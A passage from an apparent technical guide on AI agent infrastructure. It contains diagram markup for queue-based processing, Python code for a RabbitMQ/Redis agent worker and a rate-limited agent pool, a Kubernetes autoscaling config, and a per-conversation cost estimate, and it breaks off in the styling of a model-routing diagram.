    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="5" data-step-current="5" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Ai Agents</p>
    <h1>Queue-Based Processing</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 1284 460" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="10-agent-infrastructure-5-5-title 10-agent-infrastructure-5-5-desc">
        <title id="10-agent-infrastructure-5-5-title">Queue-Based Processing</title>
        <desc id="10-agent-infrastructure-5-5-desc">Architecture diagram for Queue-Based Processing illustrating relationships across API Request, API Server (fast, stateless), Message Queue (SQS / Redis / RabbitMQ), Status DB (poll for results) and 3 related components.</desc>
        <defs>
          <pattern id="10-agent-infrastructure-5-5-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="10-agent-infrastructure-5-5-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="10-agent-infrastructure-5-5-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="10-agent-infrastructure-5-5-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="10-agent-infrastructure-5-5-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#10-agent-infrastructure-5-5-dots)" opacity="0.55"/>
        <path class="dd-line-muted" d="M 200,184 H 217 Q 220,184 220,187 V 187 Q 220,190 223,190 H 292" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-5-5-arrow)"/>
        <path class="dd-line-accent" d="M 444,175 H 464 V 180 H 536" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#10-agent-infrastructure-5-5-arrow-accent)"/>
        <path class="dd-line-muted" d="M 444,197 H 472 Q 480,197 480,205 V 336 Q 480,344 488,344 H 972 Q 980,344 980,336 V 216 Q 980,208 988,208 H 1076" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-5-5-arrow)"/>
        <path class="dd-line-muted" d="M 708,151 H 720 Q 728,151 728,143 V 90 Q 728,82 736,82 H 808" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-5-5-arrow)"/>
        <path class="dd-line-muted" d="M 708,172 H 737 Q 744,172 744,179 V 179 Q 744,186 751,186 H 808" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-5-5-arrow)"/>
        <path class="dd-line-muted" d="M 708,193 H 752 Q 760,193 760,201 V 282 Q 760,290 768,290 H 808" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-5-5-arrow)"/>
        <path class="dd-line-muted" d="M 960,86 H 988 Q 996,86 996,94 V 138 Q 996,146 1004,146 H 1076" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-5-5-arrow)"/>
        <path class="dd-line-muted" d="M 960,186 H 1004 Q 1012,186 1012,178 V 175 Q 1012,167 1020,167 H 1076" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-5-5-arrow)"/>
        <path class="dd-line-muted" d="M 960,294 H 974 a 6,6 0 0,1 12,0 H 1020 Q 1028,294 1028,286 V 195 Q 1028,187 1036,187 H 1076" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-5-5-arrow)"/>
        <path data-motion-item data-step="3" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 444,175 H 464 V 180 H 536"/>
        <rect class="dd-mask" x="1004" y="110" width="96" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="1052" y="119" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">WRITE STATUS &amp;…</text>
        <rect class="dd-mask" x="924" y="234" width="96" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="972" y="243" fill="#5a6580" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.06em">WRITE STATUS &amp;…</text>
        <g data-motion-item data-step="1" aria-label="Stage 1: API Request">
          <rect class="dd-mask" x="48" y="152" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="48" y="152" width="152" height="64" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="56" y="158" width="28" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="70" y="167" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">API</text>
          <text class="dd-txt-ink" x="124" y="195" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">API Request</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: API Server">
          <rect class="dd-mask" x="292" y="148" width="152" height="76" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="292" y="148" width="152" height="76" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="300" y="154" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="314" y="163" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">API</text>
          <text class="dd-txt-ink" x="368" y="189" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">API Server</text>
          <text class="dd-txt-muted" x="368" y="207" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(fast, stateless)</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: Message Queue">
          <rect class="dd-mask" x="536" y="136" width="172" height="96" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="536" y="136" width="172" height="96" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="544" y="142" width="36" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="562" y="151" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">QUEUE</text>
          <text class="dd-txt-ink" x="622" y="187" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Message Queue</text>
          <text class="dd-txt-muted" x="622" y="205" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(SQS / Redis / RabbitMQ)</text>
          <text class="dd-wm-accent" x="700" y="226" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: Agent Worker 1, Agent Worker 2, Agent Worker N">
          <rect class="dd-mask" x="808" y="48" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="808" y="48" width="152" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="816" y="54" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="830" y="63" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="884" y="85" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Agent Worker 1</text>
          <text class="dd-txt-muted" x="884" y="103" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(polling queue)</text>
          <rect class="dd-mask" x="808" y="152" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="808" y="152" width="152" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="816" y="158" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="830" y="167" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="884" y="189" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Agent Worker 2</text>
          <text class="dd-txt-muted" x="884" y="207" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(polling queue)</text>
          <rect class="dd-mask" x="808" y="256" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="808" y="256" width="152" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="816" y="262" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="830" y="271" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="884" y="293" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Agent Worker N</text>
          <text class="dd-txt-muted" x="884" y="311" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(polling queue)</text>
        </g>
        <g data-motion-item data-step="5" aria-label="Stage 5: Status DB">
          <rect class="dd-mask" x="1076" y="128" width="152" height="116" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="1076" y="128" width="152" height="116" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="1084" y="134" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="1098" y="143" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">DB</text>
          <text class="dd-txt-ink" x="1152" y="189" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Status DB</text>
          <text class="dd-txt-muted" x="1152" y="207" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(poll for results)</text>
        </g>
        <line class="dd-rule" x1="40" y1="408" x2="1244" y2="408" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="424" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-input" x="40" y="436" width="14" height="10" rx="2" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="444" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Input / actor</text>
        <rect class="dd-box-store" x="150" y="436" width="14" height="10" rx="2" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
        <text class="dd-txt-muted" x="170" y="444" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Store / state</text>
        <rect class="dd-box-focal" x="260" y="436" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="280" y="444" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
        <rect class="dd-box-backend" x="380" y="436" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="400" y="444" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>5</span> of 5</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

```python
# Queue-based agent worker
import asyncio
import json
from dataclasses import dataclass
from enum import Enum

import aio_pika
import redis.asyncio as redis


class JobStatus(str, Enum):
    QUEUED = "queued"
    PROCESSING = "processing"
    COMPLETED = "completed"
    FAILED = "failed"


@dataclass(frozen=True)
class AgentJob:
    job_id: str
    user_id: str
    message: str
    conversation_id: str
    priority: int = 0


class AgentWorker:
    def __init__(self, redis_url: str, rabbitmq_url: str):
        self.redis_client = redis.from_url(redis_url)
        self.rabbitmq_url = rabbitmq_url
        self.semaphore = asyncio.Semaphore(20)  # Max concurrent agents

    async def start(self):
        connection = await aio_pika.connect_robust(self.rabbitmq_url)
        channel = await connection.channel()
        await channel.set_qos(prefetch_count=20)

        queue = await channel.declare_queue(
            "agent_jobs",
            durable=True,
            arguments={"x-max-priority": 10}
        )

        async with queue.iterator() as queue_iter:
            async for message in queue_iter:
                async with message.process():
                    job = AgentJob(**json.loads(message.body))
                    await self.semaphore.acquire()
                    asyncio.create_task(self._process_with_release(job))

    async def _process_with_release(self, job: AgentJob):
        try:
            await self.process_job(job)
        finally:
            self.semaphore.release()

    async def process_job(self, job: AgentJob):
        await self._update_status(job.job_id, JobStatus.PROCESSING)

        try:
            result = await run_agent(job)
            await self._update_status(
                job.job_id,
                JobStatus.COMPLETED,
                result=result
            )
        except Exception as e:
            await self._update_status(
                job.job_id,
                JobStatus.FAILED,
                error=str(e)
            )

    async def _update_status(
        self,
        job_id: str,
        status: JobStatus,
        result: str | None = None,
        error: str | None = None,
    ):
        data = {"status": status.value}
        if result is not None:
            data["result"] = result
        if error is not None:
            data["error"] = error

        await self.redis_client.hset(f"job:{job_id}", mapping=data)
        await self.redis_client.expire(f"job:{job_id}", 86400)  # 24h TTL
```

### Concurrency Patterns

```python
# Concurrent agent execution with resource management
import asyncio
from contextlib import asynccontextmanager


class AgentPool:
    """Manages a pool of concurrent agent executions with resource limits."""

    def __init__(
        self,
        max_concurrent: int = 50,
        max_llm_calls_per_second: int = 100,
    ):
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.rate_limiter = TokenBucketRateLimiter(
            rate=max_llm_calls_per_second,
            capacity=max_llm_calls_per_second
        )
        self.active_agents: dict[str, AgentExecution] = {}

    @asynccontextmanager
    async def acquire(self, agent_id: str):
        await self.semaphore.acquire()
        execution = AgentExecution(agent_id, self.rate_limiter)
        self.active_agents[agent_id] = execution
        try:
            yield execution
        finally:
            del self.active_agents[agent_id]
            self.semaphore.release()

    async def run_agent(self, agent_id: str, request: AgentRequest):
        async with self.acquire(agent_id) as execution:
            return await execution.run(request)

    def get_stats(self) -> dict:
        return {
            "active_agents": len(self.active_agents),
            "available_slots": self.semaphore._value,
            "rate_limiter_tokens": self.rate_limiter.available_tokens,
        }


class TokenBucketRateLimiter:
    """Rate limiter for LLM API calls across all agents."""

    def __init__(self, rate: float, capacity: float):
        self.rate = rate
        self.capacity = capacity
        self.tokens = capacity
        self.last_refill = asyncio.get_event_loop().time()
        self.lock = asyncio.Lock()

    async def acquire(self):
        while True:
            async with self.lock:
                now = asyncio.get_event_loop().time()
                elapsed = now - self.last_refill
                self.tokens = min(
                    self.capacity,
                    self.tokens + elapsed * self.rate
                )
                self.last_refill = now

                if self.tokens >= 1:
                    self.tokens -= 1
                    return

            await asyncio.sleep(0.01)

    @property
    def available_tokens(self) -> float:
        return self.tokens
```

### Auto-Scaling Configuration

```yaml
# Kubernetes HPA for agent workers
apiVersion: autoscaling/v2
kind: HorizontalPodAutoscaler
metadata:
  name: agent-worker-hpa
spec:
  scaleTargetRef:
    apiVersion: apps/v1
    kind: Deployment
    name: agent-worker
  minReplicas: 2
  maxReplicas: 50
  behavior:
    scaleUp:
      stabilizationWindowSeconds: 60
      policies:
        - type: Pods
          value: 5
          periodSeconds: 60
    scaleDown:
      stabilizationWindowSeconds: 300 # Slow scale-down (agents are long-lived)
      policies:
        - type: Pods
          value: 2
          periodSeconds: 120
  metrics:
    # Scale on queue depth
    - type: External
      external:
        metric:
          name: rabbitmq_queue_messages
          selector:
            matchLabels:
              queue: agent_jobs
        target:
          type: AverageValue
          averageValue: '5' # 5 messages per pod
    # Also scale on active agent count
    - type: Pods
      pods:
        metric:
          name: active_agents
        target:
          type: AverageValue
          averageValue: '30' # Target 30 agents per pod
```

---

## 3. Cost Optimization

### The Agent Cost Equation

```
Total Cost = SUM over all requests of:
  (Input Tokens x Input Price) +
  (Output Tokens x Output Price) +
  (Tool Execution Cost) +
  (Infrastructure Cost)

For a typical agent conversation:
  Input:  ~5,000 tokens x $3/M   = $0.015
  Output: ~2,000 tokens x $15/M  = $0.030
  Tools:  3 calls x ~$0.001      = $0.003
  Infra:  ~5s compute             = $0.0001
                                  ---------
  Total per conversation:          ~$0.05

  At 100K conversations/day:       $5,000/day = $150K/month
```

### Model Routing (Tiered Intelligence)

The single most impactful cost optimization: use the right model for the right task.

```html preview title="Model Routing (Tiered Intelligence)"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Model Routing (Tiered Intelligence)</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
      --font-sans: 'Geist', system-ui, sans-serif;
      --font-sans-cjk: 'Geist', 'PingFang SC', 'Noto Sans SC', 'Noto Sans TC', 'Microsoft YaHei', sans-serif;
      --font-serif: 'Instrument Serif', 'Noto Serif', 'Noto Serif KR', 'Noto Serif TC', 'PingFang SC', serif;
      --font-mono: 'Geist Mono', ui-monospace, monospace;
      --motion-fast: 160ms;
      --motion-step: 420ms;
      --motion-hold: 560ms;
      --motion-total: 1600ms;
      --motion-ease: cubic-bezier(.2,.8,.2,1);
    }
    :root[data-theme="dark"] {
      color-scheme: dark;
      --color-paper: #2d3142;
      --color-paper-2: #393e53;
      --color-card: #393e53;
      --color-ink: #f5f5f5;
      --color-muted: #bfc0c0;
      --color-soft: #949eb2;
      --color-rule: rgba(245,245,245,0.12);
      --color-rule-solid: rgba(191,192,192,0.25);
      --color-accent: #f08a59;
      --color-accent-tint: rgba(240,138,89,0.12);
      --color-link: #739fdf;
    }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        color-scheme: dark;
        --color-paper: #2d3142;
        --color-paper-2: #393e53;
        --color-card: #393e53;
        --color-ink: #f5f5f5;
        --color-muted: #bfc0c0;
        --color-soft: #949eb2;
        --color-rule: rgba(245,245,245,0.12);
        --color-rule-solid: rgba(191,192,192,0.25);
        --color-accent: #f08a59;
        --color-accent-tint: rgba(240,138,89,0.12);
        --color-link: #739fdf;
      }
    }
    :root[data-theme="dark"] .dd-bg,
    :root[data-theme="dark"] .dd-mask { fill: #2d3142; }
    :root[data-theme="dark"] .dd-dot { fill: rgba(245,245,245,0.10); }
    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
    :root[data-theme="dark"] .dd-box-backend { fill: #393e53; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-box-store { fill: rgba(245,245,245,0.06); stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-box-external { fill: rgba(245,245,245,0.04); stroke: rgba(245,245,245,0.32); }
    :root[data-theme="dark"] .dd-box-input { fill: rgba(191,192,192,0.10); stroke: #949eb2; }
    :root[data-theme="dark"] .dd-box-optional { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.26); }
    :root[data-theme="dark"] .dd-box-security { fill: rgba(240,138,89,0.07); stroke: rgba(240,138,89,0.60); }
    :root[data-theme="dark"] .dd-tag-focal { stroke: rgba(240,138,89,0.55); }
    :root[data-theme="dark"] .dd-tag-ink { stroke: rgba(245,245,245,0.38); }
    :root[data-theme="dark"] .dd-tag-muted { stroke: rgba(191,192,192,0.45); }
    :root[data-theme="dark"] .dd-tag-soft { stroke: rgba(148,158,178,0.45); }
    :root[data-theme="dark"] .dd-txt-ink { fill: #f5f5f5; }
    :root[data-theme="dark"] .dd-txt-muted { fill: #bfc0c0; }
